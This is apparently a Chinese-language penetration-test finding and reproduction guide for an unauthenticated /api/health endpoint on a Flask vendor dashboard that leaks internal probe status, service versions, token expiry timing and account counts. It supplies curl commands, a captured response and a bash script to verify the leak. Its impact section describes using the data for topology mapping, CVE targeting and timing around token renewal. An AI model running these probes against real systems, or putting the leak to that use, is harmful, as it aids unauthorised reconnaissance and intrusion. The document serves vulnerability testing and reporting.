# 供应商看板 /api/health 零凭据泄露内部探针全量详情

## 1. 适用面与指纹

- 目标形态：自研「供应商 / 渠道看板」Web 应用，后端 Flask + Werkzeug（响应头 `Server: Werkzeug/3.1.9 Python/3.11.18`），独立监听高位端口（本例 8720），常与主站不在同一端口。
- 首页返回单页 HTML（本例约 103KB），业务 API 前缀 `/api/*`。
- 鉴权形态：统一登录中间件，未登录统一返回
  `401 {"ok": false, "error": "请先登录", "login_required": true}`。
- `/api/health` 是一条把多个上游探测结果聚合返回的运维端点，名字像健康检查，实际是内部基础设施探针面板。

## 2. 前置条件

- 目标高位端口公网可达（该面板常不与主站同端口；需从同源主机端口面扫描或首页 JS 里的 API base 里找出来）。
- 零账号 / 零 Cookie / 零 Token / 零 Authorization。
- `curl --noproxy '*'` 直连（走本机或平台 mitm 代理会被改写，是本类目标最常见的假阴性来源）。
- 全程只读 GET，串行 ≥2s。

## 3. 复现步骤与判据

### 3.1 主判据：匿名读取探针全量详情

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
H='http://<TARGET_IP>:<PORT>'

curl -sS --noproxy '*' -A "$UA" -H 'Accept: application/json' \
     -D health.hdr -o health.body -w '\n[%{http_code} %{size_download} %{content_type}]\n' \
     "$H/api/health"
```

实测响应（原样，480B）：

```http
HTTP/1.1 200 OK
Server: Werkzeug/3.1.9 Python/3.11.18
Content-Type: application/json; charset=utf-8
Content-Length: 480
```

```json
{
  "ok": true,
  "probes": {
    "5051": {"ok": false, "error": "URLError: <urlopen error [Errno 111] Connection refused>"},
    "8876": {"ok": true, "service": "standalone-401-relogin", "version": "1.1.0"},
    "site15": {"ok": true, "http_status": 200, "token": {"state": "valid", "expires_at": 1795066141, "expires_text": "2026-11-19 13:29", "seconds_left": 649098}},
    "codex2api": {"ok": true, "http_status": 200, "accounts": 59}
  }
}
```

判据（三条同时成立才算命中）：

1. HTTP 200 + `Content-Type: application/json`，body 顶层有 `ok` 与 `probes`；
2. `probes` 的每个键是一个内部上游/依赖的别名，值为对象，含以下任一：
   - `ok` 布尔 + `error`（如 `Connection refused`）→ 内部端口连通性；
   - `service` + `version` → 上游服务名与精确版本；
   - `token.state` / `token.expires_at` / `token.expires_text` / `token.seconds_left` → 凭据生命周期元数据；
   - `accounts` → 上游站点账号池规模；
3. 上述内容在**零凭据**下返回。

> 脱敏口径：本例只泄露 token 的 `state/expires_at/seconds_left` 元数据，**没有** token 明文。不要把「到期时间泄露」写成「令牌泄露」。

### 3.2 同刻鉴权基线（关键，排除「整站无鉴权」）

```bash
for p in /api/vendors /api/settings /api/accounts /api/stats /api/audit /api/monitor/status /api/site15/status; do
  printf '%-24s ' "$p"
  curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' "$H$p"
done
```

期望：全部 `401` + `{"ok": false, "error": "请先登录", "login_required": true}`。

判定：业务端点全 401、只有 `/api/health` 200 ⇒ 鉴权中间件确实存在，`/api/health` 是被白名单放过 / 漏挂的单个路径，不是全站放行、也不是反代全量兜底。这条基线是本条与「公开健康检查」区分开的唯一证据，不能省。

### 3.3 探针实时性确认（可选但建议）

间隔 ≥30s 再打一次 `/api/health`：

- `token.seconds_left` 单调递减、`expires_text` 不变 → 实时计算，不是静态缓存页；
- 某个 `probes.*.ok` 在两次之间翻转 → 直接证明是实时探测上游，可用于判断上游可用性窗口。

### 3.4 负控（排除 SPA 兜底与随机路径）

```bash
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download} %{content_type}\n' "$H/api/zzz_rand<随机5位>"
```

期望：404 + HTML（前端/框架兜底），而非 200 JSON。若随机路径也 200 JSON，先怀疑是反代统一兜底或 WAF 伪响应，本条判据不成立。

## 4. 影响与定级

- 泄露内容：内部上游**哪些活着、哪些端口拒绝**、上游**服务名 + 精确版本**、上游站点**令牌生命周期**（state / 到期时间戳 / 剩余秒数）、上游**账号池规模**。
- 利用价值：
  - 内部拓扑测绘：不用扫内网就能知道后端有哪几套服务、跑在哪些端口、版本多少；
  - 版本锁定：`service + version` 可精确对应某次发布，用于判断某 CVE / 已验证打法在该上游是否适用；
  - 节奏推算：`seconds_left` 可推算令牌续期窗口，用于选择在上游令牌刚刷新 / 即将过期的时间点做验证，避开旧令牌失效造成的假阴性；
  - 规模评估：`accounts` 直接给出上游账号池大小，可判断该上游是否值得继续投入。
- 不含凭据明文、无身份获取、无写面、无资金影响 ⇒ **low**。
- 若后续发现该端点还回吐 token 明文、cookie、连接串，或支持 POST/PUT 改探针配置，应升为 high。

## 5. 失败 / 行为差异的常见原因

1. **走了代理**：未加 `--noproxy '*'` → 000 / TLS EOF / 响应被网关页替换，结论作废。这是本类目标第一假阴性来源。
2. **端口不对**：该看板常与主站不同端口，直接打主站域名的 443 只会拿到主站前端。先扫同源主机高位端口，或从首页 JS 的 API base 反推。
3. **404 / SPA HTML**：该实例未注册 `/api/health`，或该路径被反代静态兜底。换端口 / 换实例，不要直接下「已修复」结论。
4. **401**：`/api/health` 已被纳入登录中间件（或前置反代加了鉴权层），本条不成立。
5. **200 但 body 只有 `{"status":"ok"}`**：那是通用健康检查，不含任何探针，价值仅限指纹，不要按本条记。
6. **probes 全 `ok:false`**：上游确实全挂或内网不可达，仍是零凭据信息泄露（泄露了「有哪些上游、叫什么」），只是可读的状态字段变少。
7. **200 但 JSON 里出现 `error` 含内网 IP / 域名**：这是更高价值的泄露（内网地址），单独记录，不要与本条混写。

## 6. 一键复核脚本

```bash
#!/usr/bin/env bash
# 用法: bash probe_vendor_health.sh <HOST:PORT>
T=${1:?host:port}; H="http://$T"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
C=(curl -sS --noproxy '*' -A "$UA" -H 'Accept: application/json')

echo '[1] /api/health 主判据'
"${C[@]}" -D health.hdr -o health.body -w '[%{http_code} %{size_download} %{content_type}]\n' "$H/api/health"
head -c 800 health.body; echo

echo '[2] 鉴权基线（应全 401）'
for p in /api/vendors /api/settings /api/accounts /api/stats /api/audit; do
  printf '%-20s ' "$p"
  "${C[@]}" -o /dev/null -w '%{http_code} %{size_download}\n' "$H$p"
done

echo '[3] 负控（应 404 + HTML）'
"${C[@]}" -o /dev/null -w '%{http_code} %{size_download} %{content_type}\n' "$H/api/zzz_rand$RANDOM"

echo '[4] 30s 后复查 seconds_left 是否递减（实时性）'
sleep 30
"${C[@]}" "$H/api/health" | tr ',' '\n' | grep -E 'seconds_left|expires_at|accounts|version'
```

五段全绿（1 命中 200 JSON 探针 / 2 全 401 / 3 404 HTML / 4 秒数递减）即判定成立。